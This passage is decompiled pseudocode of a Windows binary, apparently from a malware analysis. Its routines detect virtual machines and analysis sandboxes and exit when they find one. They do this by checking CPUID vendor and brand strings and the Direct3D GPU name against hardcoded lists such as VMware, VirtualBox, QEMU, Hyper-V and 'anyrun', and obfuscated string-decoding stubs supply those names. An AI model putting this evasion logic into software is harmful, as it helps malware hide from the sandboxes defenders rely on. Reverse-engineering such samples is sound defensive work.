  FUN_140002ff0(param_2 + 0x11,param_1[6]);
  param_2[0x13] = 0;
  return;
}

/* ---- antivm_check_cpuid @ 0x140003190 ---- */
/* WARNING: Removing unreachable block (ram,0x00014000351b) */
/* WARNING: Removing unreachable block (ram,0x0001400034ef) */
/* WARNING: Removing unreachable block (ram,0x0001400034c3) */
/* WARNING: Removing unreachable block (ram,0x00014000320e) */
/* WARNING: Removing unreachable block (ram,0x0001400031b9) */

void antivm_check_cpuid(void)

{
  undefined8 *puVar1;
  undefined4 *puVar2;
  int iVar3;
  char *pcVar4;
  longlong *local_158;
  longlong *local_150;
  byte local_145 [4];
  undefined1 auStack_141 [4];
  undefined1 auStack_13d [4];
  undefined1 local_139;
  undefined4 local_138;
  undefined4 local_134;
  undefined4 local_130;
  undefined4 local_12c [4];
  uint local_11c;
  undefined8 local_118;
  uint local_110;
  undefined4 uStack_10c;
  longlong *local_108;
  longlong *local_100;
  undefined4 local_f8;
  undefined4 local_f4;
  undefined4 local_f0;
  undefined4 local_ec;
  undefined4 local_e8;
  undefined4 local_e4;
  undefined4 local_e0;
  undefined4 local_dc;
  undefined4 local_d8;
  undefined4 local_d4;
  undefined4 local_d0;
  undefined4 local_cc;
  char *local_c8;
  longlong *local_c0;
  byte *local_b8;
  longlong *local_b0;
  longlong local_a8;
  longlong local_a0;
  longlong local_98;
  longlong local_90;
  longlong local_88;
  longlong local_80;
  longlong local_78;
  longlong local_70;
  longlong local_68;
  longlong local_60;
  longlong local_58;
  longlong local_50;
  longlong local_48;
  longlong local_40;
  longlong local_38 [6];
  undefined1 local_8;
  
  puVar1 = (undefined8 *)cpuid_Version_info(1);
  local_118 = *puVar1;
  _local_110 = CONCAT44(*(undefined4 *)(puVar1 + 1),*(uint *)((longlong)puVar1 + 0xc));
  local_11c = (uint)((*(uint *)((longlong)puVar1 + 0xc) & 0x80000000) != 0);
  if (local_11c != 0) {
    FUN_140040280((undefined1 *)&local_138,0,0x10);
    puVar2 = (undefined4 *)cpuid(0x40000000);
    local_138 = *puVar2;
    local_134 = puVar2[1];
    local_12c[0] = puVar2[2];
    local_130 = puVar2[3];
    FUN_140040280(local_145,0,0xd);
    FUN_140002200(local_145,(undefined1 *)&local_134,4);
    FUN_140002200(auStack_141,(undefined1 *)&local_130,4);
    FUN_140002200(auStack_13d,(undefined1 *)local_12c,4);
    local_139 = 0;
    local_a8 = str_1400035a0() /* "KVMKVMKVM" */;
    local_a0 = str_1400035f0() /* "VMwareVMware" */;
    local_98 = str_140003640() /* "XenVMMXenVMM" */;
    local_90 = str_140003690() /* "prl hyperv " */;
    local_88 = str_1400036e0() /* "VBoxVBoxVBox" */;
    local_80 = str_140003730() /* "QEMU" */;
    local_b0 = &local_78;
    local_150 = &local_a8;
    local_100 = local_150;
    for (; local_150 != local_b0; local_150 = local_150 + 1) {
      local_b8 = (byte *)*local_150;
      iVar3 = FUN_1400020b0(local_145,local_b8);
      if (iVar3 == 0) {
                    /* WARNING: Subroutine does not return */
        ExitProcess(0);
      }
    }
    local_78 = str_140003780() /* "KVM" */;
    local_70 = str_1400037d0() /* "VMware" */;
    local_68 = str_140003820() /* "Xen" */;
    local_60 = str_140003870() /* "prl" */;
    local_58 = str_1400038c0() /* "VBox" */;
    local_50 = str_140003910() /* "QEMU" */;
    local_48 = str_140003960() /* "Hyper" */;
    local_40 = str_1400039b0() /* "Broadwell" */;
    local_c0 = local_38;
    local_158 = &local_78;
    local_108 = local_158;
    for (; local_158 != local_c0; local_158 = local_158 + 1) {
      local_c8 = (char *)*local_158;
      pcVar4 = FUN_140002120((char *)local_145,local_c8);
      if (pcVar4 != (char *)0x0) {
                    /* WARNING: Subroutine does not return */
        ExitProcess(0);
      }
    }
  }
  FUN_140040280((undefined1 *)local_38,0,0x31);
  FUN_140040280((undefined1 *)&local_f8,0,0x30);
  puVar2 = (undefined4 *)cpuid_brand_part1_info(0x80000002);
  local_f8 = *puVar2;
  local_f4 = puVar2[1];
  local_ec = puVar2[2];
  local_f0 = puVar2[3];
  puVar2 = (undefined4 *)cpuid_brand_part2_info(0x80000003);
  local_e8 = *puVar2;
  local_e4 = puVar2[1];
  local_dc = puVar2[2];
  local_e0 = puVar2[3];
  puVar2 = (undefined4 *)cpuid_brand_part3_info(0x80000004);
  local_d8 = *puVar2;
  local_d4 = puVar2[1];
  local_cc = puVar2[2];
  local_d0 = puVar2[3];
  FUN_140002200((undefined1 *)local_38,(undefined1 *)&local_f8,0x30);
  local_8 = 0;
  pcVar4 = (char *)str_140003a00() /* "EPYC" */;
  pcVar4 = FUN_140002120((char *)local_38,pcVar4);
  if (pcVar4 != (char *)0x0) {
                    /* WARNING: Subroutine does not return */
    ExitProcess(0);
  }
  return;
}

/* ---- str_1400035a0 @ 0x1400035a0 ---- */
longlong str_1400035a0(void)

{
  FUN_1400a4ad0(0x1400a727a,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x252);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x252;
}

/* ---- str_1400035f0 @ 0x1400035f0 ---- */
longlong str_1400035f0(void)

{
  FUN_1400a4e30(0x1400a7284,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x25c);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x25c;
}

/* ---- str_140003640 @ 0x140003640 ---- */
longlong str_140003640(void)

{
  FUN_1400a4e30(0x1400a7291,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x269);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x269;
}

/* ---- str_140003690 @ 0x140003690 ---- */
longlong str_140003690(void)

{
  FUN_1400a4cb0(0x1400a729e,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x276);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x276;
}

/* ---- str_1400036e0 @ 0x1400036e0 ---- */
longlong str_1400036e0(void)

{
  FUN_1400a4e30(0x1400a72aa,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x282);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x282;
}

/* ---- str_140003730 @ 0x140003730 ---- */
longlong str_140003730(void)

{
  FUN_1400a4b30(0x1400a72b7,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x28f);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x28f;
}

/* ---- str_140003780 @ 0x140003780 ---- */
longlong str_140003780(void)

{
  FUN_1400a48c0(0x1400a72bc,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x294);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x294;
}

/* ---- str_1400037d0 @ 0x1400037d0 ---- */
longlong str_1400037d0(void)

{
  FUN_1400a4a70(0x1400a72c0,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x298);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x298;
}

/* ---- str_140003820 @ 0x140003820 ---- */
longlong str_140003820(void)

{
  FUN_1400a48c0(0x1400a72c7,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x29f);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x29f;
}

/* ---- str_140003870 @ 0x140003870 ---- */
longlong str_140003870(void)

{
  FUN_1400a48c0(0x1400a72cb,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x2a3);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x2a3;
}

/* ---- str_1400038c0 @ 0x1400038c0 ---- */
longlong str_1400038c0(void)

{
  FUN_1400a4b30(0x1400a72cf,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x2a7);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x2a7;
}

/* ---- str_140003910 @ 0x140003910 ---- */
longlong str_140003910(void)

{
  FUN_1400a4b30(0x1400a72d4,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x2ac);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x2ac;
}

/* ---- str_140003960 @ 0x140003960 ---- */
longlong str_140003960(void)

{
  FUN_1400a4a10(0x1400a72d9,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x2b1);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x2b1;
}

/* ---- str_1400039b0 @ 0x1400039b0 ---- */
longlong str_1400039b0(void)

{
  FUN_1400a4ad0(0x1400a72df,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x2b7);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x2b7;
}

/* ---- str_140003a00 @ 0x140003a00 ---- */
longlong str_140003a00(void)

{
  FUN_1400a4b30(0x1400a72e9,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x2c1);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x2c1;
}

/* ---- antivm_check_gpu @ 0x140003a50 ---- */
/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

void antivm_check_gpu(void)

{
  int iVar1;
  LPCSTR pCVar2;
  HMODULE hModule;
  FARPROC pFVar3;
  longlong *plVar4;
  ulonglong uVar5;
  char *pcVar6;
  ulonglong local_478;
  ulonglong local_470;
  undefined1 local_458 [512];
  byte abStack_258 [592];
  
  if (*(int *)(*(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
              0x1240) < DAT_1400ab188) {
    FUN_1400a68b0(&DAT_1400ab188);
    if (DAT_1400ab188 == -1) {
      _DAT_1400ab120 = str_140003de0() /* "Microsoft Basic Render Driver" */;
      _DAT_1400ab128 = str_140003e30() /* "VMware SVGA II" */;
      _DAT_1400ab130 = str_140003e80() /* "VMware SVGA 3D" */;
      _DAT_1400ab138 = str_140003ed0() /* "VirtualBox Graphics Adapter" */;
      _DAT_1400ab140 = str_140003f20() /* "VirtualBox WDDM" */;
      _DAT_1400ab148 = str_140003f70() /* "QXL" */;
      _DAT_1400ab150 = str_140003fc0() /* "Virtio GPU" */;
      _DAT_1400ab158 = str_140004010() /* "Hyper-V Video" */;
      _DAT_1400ab160 = str_140004060() /* "Parallels Display Adapter" */;
      _DAT_1400ab168 = str_1400040b0() /* "Parallels Display Adapter (WDDM)" */;
      _DAT_1400ab170 = str_140004100() /* "Citrix Indirect Display Adapter" */;
      _DAT_1400ab178 = str_140004150() /* "Standard VGA Graphics Adapter" */;
      _DAT_1400ab180 = str_1400041a0() /* "anyrun GPU" */;
      FUN_1400a692c(&DAT_1400ab188);
    }
  }
  if (*(int *)(*(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
              0x1240) < DAT_1400ab1d0) {
    FUN_1400a68b0(&DAT_1400ab1d0);
    if (DAT_1400ab1d0 == -1) {
      _DAT_1400ab190 = str_1400041f0() /* "VMware" */;
      _DAT_1400ab198 = str_140004240() /* "VirtualBox" */;
      _DAT_1400ab1a0 = str_140004290() /* "QXL" */;
      _DAT_1400ab1a8 = str_1400042e0() /* "Virtio" */;
      _DAT_1400ab1b0 = str_140004330() /* "Hyper-V" */;
      _DAT_1400ab1b8 = str_140004380() /* "Parallels" */;
      _DAT_1400ab1c0 = str_1400043d0() /* "Citrix" */;
      _DAT_1400ab1c8 = str_140004420() /* "anyrun" */;
      FUN_1400a692c(&DAT_1400ab1d0);
    }
  }
  pCVar2 = (LPCSTR)str_140004470() /* "d3d9.dll" */;
  hModule = LoadLibraryA(pCVar2);
  if (hModule == (HMODULE)0x0) {
                    /* WARNING: Subroutine does not return */
    ExitProcess(0);
  }
  pCVar2 = (LPCSTR)str_1400044c0() /* "Direct3DCreate9" */;
  pFVar3 = GetProcAddress(hModule,pCVar2);
  if (pFVar3 == (FARPROC)0x0) {
                    /* WARNING: Subroutine does not return */
    ExitProcess(0);
  }
  plVar4 = (longlong *)(*pFVar3)();
  if (plVar4 == (longlong *)0x0) {
                    /* WARNING: Subroutine does not return */
    ExitProcess(0);
  }
  iVar1 = (**(code **)(*plVar4 + 0x28))(plVar4,0,0,local_458);
  if (iVar1 < 0) {
    (**(code **)(*plVar4 + 0x10))();
                    /* WARNING: Subroutine does not return */
    ExitProcess(0);
  }
  local_470 = 0;
  while( true ) {
    uVar5 = FUN_1400a41c0();
    if (uVar5 <= local_470) {
      local_478 = 0;
      while( true ) {
        uVar5 = FUN_1400a41d0();
        if (uVar5 <= local_478) {
          (**(code **)(*plVar4 + 0x10))();
          return;
        }
        pcVar6 = FUN_140002120((char *)abStack_258,*(char **)(&DAT_1400ab190 + local_478 * 8));
        if (pcVar6 != (char *)0x0) break;
        local_478 = local_478 + 1;
      }
      (**(code **)(*plVar4 + 0x10))();
                    /* WARNING: Subroutine does not return */
      ExitProcess(0);
    }
    iVar1 = FUN_1400020b0(abStack_258,*(byte **)(&DAT_1400ab120 + local_470 * 8));
    if (iVar1 == 0) break;
    local_470 = local_470 + 1;
  }
  (**(code **)(*plVar4 + 0x10))();
                    /* WARNING: Subroutine does not return */
  ExitProcess(0);
}

/* ---- str_140003de0 @ 0x140003de0 ---- */
longlong str_140003de0(void)

{
  FUN_1400a4ef0(0x1400a72ee,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x2d0);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x2d0;
}

/* ---- str_140003e30 @ 0x140003e30 ---- */
longlong str_140003e30(void)

{
  FUN_1400a4e90(0x1400a730c,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x2ee);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x2ee;
}

/* ---- str_140003e80 @ 0x140003e80 ---- */
longlong str_140003e80(void)

{
  FUN_1400a4e90(0x1400a731b,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x2fd);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x2fd;
}

/* ---- str_140003ed0 @ 0x140003ed0 ---- */
longlong str_140003ed0(void)

{
  FUN_1400a4f50(0x1400a732a,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x310);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x310;
}

/* ---- str_140003f20 @ 0x140003f20 ---- */
longlong str_140003f20(void)

{
  FUN_1400a4fb0(0x1400a7346,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x330);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x330;
}

/* ---- str_140003f70 @ 0x140003f70 ---- */
longlong str_140003f70(void)

{
  FUN_1400a48c0(0x1400a7356,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x340);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x340;
}

/* ---- str_140003fc0 @ 0x140003fc0 ---- */
longlong str_140003fc0(void)

{
  FUN_1400a49b0(0x1400a735a,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x344);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x344;
}

/* ---- str_140004010 @ 0x140004010 ---- */
longlong str_140004010(void)

{
  FUN_1400a4c50(0x1400a7365,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x34f);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x34f;
}

/* ---- str_140004060 @ 0x140004060 ---- */
longlong str_140004060(void)

{
  FUN_1400a5010(0x1400a7373,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x360);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x360;
}

/* ---- str_1400040b0 @ 0x1400040b0 ---- */
longlong str_1400040b0(void)

{
  FUN_1400a5070(0x1400a738d,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x380);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x380;
}

/* ---- str_140004100 @ 0x140004100 ---- */
longlong str_140004100(void)

{
  FUN_1400a50d0(0x1400a73ae,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x3b0);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x3b0;
}

/* ---- str_140004150 @ 0x140004150 ---- */
longlong str_140004150(void)

{
  FUN_1400a4ef0(0x1400a73ce,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x3d0);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x3d0;
}

/* ---- str_1400041a0 @ 0x1400041a0 ---- */
longlong str_1400041a0(void)

{
  FUN_1400a49b0(0x1400a73ec,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x3ee);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x3ee;
}

/* ---- str_1400041f0 @ 0x1400041f0 ---- */
longlong str_1400041f0(void)

{
  FUN_1400a4a70(0x1400a73f7,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x3f9);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x3f9;
}

/* ---- str_140004240 @ 0x140004240 ---- */
longlong str_140004240(void)

{
  FUN_1400a49b0(0x1400a73fe,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x400);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x400;
}

/* ---- str_140004290 @ 0x140004290 ---- */
longlong str_140004290(void)

{
  FUN_1400a48c0(0x1400a7409,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x40b);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x40b;
}

/* ---- str_1400042e0 @ 0x1400042e0 ---- */
longlong str_1400042e0(void)

{
  FUN_1400a4a70(0x1400a740d,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x40f);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x40f;
}

/* ---- str_140004330 @ 0x140004330 ---- */
longlong str_140004330(void)

{
  FUN_1400a4b90(0x1400a7414,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x416);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x416;
}

/* ---- str_140004380 @ 0x140004380 ---- */
longlong str_140004380(void)

{
  FUN_1400a4ad0(0x1400a741c,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x41e);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x41e;
}

/* ---- str_1400043d0 @ 0x1400043d0 ---- */
longlong str_1400043d0(void)

{
  FUN_1400a4a70(0x1400a7426,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x428);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x428;
}

/* ---- str_140004420 @ 0x140004420 ---- */
longlong str_140004420(void)

{
  FUN_1400a4a70(0x1400a742d,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x42f);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x42f;
}

/* ---- str_140004470 @ 0x140004470 ---- */
longlong str_140004470(void)

{
  FUN_1400a4d10(0x1400a7434,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x436);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x436;
}

/* ---- str_1400044c0 @ 0x1400044c0 ---- */
longlong str_1400044c0(void)

{
  FUN_1400a4fb0(0x1400a743d,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x440);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x440;
}

/* ---- antivm_check_cpu_model @ 0x140004510 ---- */
/* WARNING: Removing unreachable block (ram,0x00014000459e) */
/* WARNING: Removing unreachable block (ram,0x000140004565) */
/* WARNING: Removing unreachable block (ram,0x000140004530) */

void antivm_check_cpu_model(void)

{
  undefined4 *puVar1;
  char *pcVar2;
  bool bVar3;
  undefined4 local_48;
  undefined4 local_44;
  undefined4 local_40;
  undefined4 local_3c;
  char local_38 [16];
  undefined1 auStack_28 [16];
  undefined1 auStack_18 [16];
  undefined1 local_8;
  
  FUN_140040280(local_38,0,0x31);
  puVar1 = (undefined4 *)cpuid_brand_part1_info(0x80000002);
  local_48 = *puVar1;
  local_44 = puVar1[1];
  local_3c = puVar1[2];
  local_40 = puVar1[3];
  FUN_140002200(local_38,(undefined1 *)&local_48,0x10);
  puVar1 = (undefined4 *)cpuid_brand_part2_info(0x80000003);
  local_48 = *puVar1;
  local_44 = puVar1[1];
  local_3c = puVar1[2];
  local_40 = puVar1[3];
  FUN_140002200(auStack_28,(undefined1 *)&local_48,0x10);
  puVar1 = (undefined4 *)cpuid_brand_part3_info(0x80000004);
  local_48 = *puVar1;
  local_44 = puVar1[1];
  local_3c = puVar1[2];
  local_40 = puVar1[3];
  FUN_140002200(auStack_18,(undefined1 *)&local_48,0x10);
  local_8 = 0;
  pcVar2 = (char *)str_140004630() /* "Broadwell" */;
  pcVar2 = FUN_140002120(local_38,pcVar2);
  bVar3 = true;
  if (pcVar2 == (char *)0x0) {
    pcVar2 = (char *)str_140004680() /* "G6900" */;
    pcVar2 = FUN_140002120(local_38,pcVar2);
    bVar3 = pcVar2 != (char *)0x0;
  }
  if (bVar3) {
                    /* WARNING: Subroutine does not return */
    ExitProcess(0);
  }
  return;
}

/* ---- str_140004630 @ 0x140004630 ---- */
longlong str_140004630(void)

{
  FUN_1400a4ad0(0x1400a744d,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x450);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x450;
}

/* ---- str_140004680 @ 0x140004680 ---- */
longlong str_140004680(void)

{
  FUN_1400a4a10(0x1400a7457,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0x45a);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0x45a;
}

